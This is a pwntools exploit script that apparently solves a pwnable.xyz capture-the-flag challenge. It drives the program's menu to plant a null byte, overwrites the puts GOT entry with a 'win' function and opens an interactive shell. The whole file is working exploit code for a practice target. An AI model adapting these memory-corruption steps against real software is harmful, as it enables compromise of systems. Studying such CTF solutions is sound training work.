from pwn import *

exe = ELF("./challenge", checksec=True)

context.binary = exe

HOST = "svc.pwnable.xyz"
PORT = 30036

gdbscript = """
decompiler connect
set follow-fork-mode child
"""

# args.LOCAL = True
# args.DEBUG = True

def conn():
    if args.LOCAL:
        r = process(exe.path)
        if args.DEBUG:
            gdb.attach(r, gdbscript=gdbscript)
    else:
        r = remote(HOST, PORT)

    return r

def fill_handle(r, opt, handle=-1):
    r.sendlineafter(b"> ", b"3")
    r.sendlineafter(b"> ", str(opt).encode())
    r.sendlineafter(b"> ", str(handle).encode())
    
def save_progress(r, s, size=-1):
    r.sendlineafter(b"> ", b"5")
    
    if b"Size: " in r.recv(timeout=1):
        r.sendline(str(size).encode())

    r.sendline(s)
    
def set_buf_to_reserve(r):
    save_progress(r, b"a" * 8)

def write_null_byte_to_buf(r):
    for _ in range(4):
        fill_handle(r, 1)
    
    fill_handle(r, 3)
    fill_handle(r, 3)
    fill_handle(r, 4)
    fill_handle(r, 5)
    
def got_overwrite(r):
    save_progress(r, b"a" * 0xa0 + pack(exe.got.puts))
    save_progress(r, pack(exe.symbols.win))
    
def main():
    r  = conn()
    
    set_buf_to_reserve(r)
    write_null_byte_to_buf(r)
    got_overwrite(r)
    
    r.sendlineafter(b"> ", b"6")
    r.interactive()
    
if __name__ == "__main__":
    main()
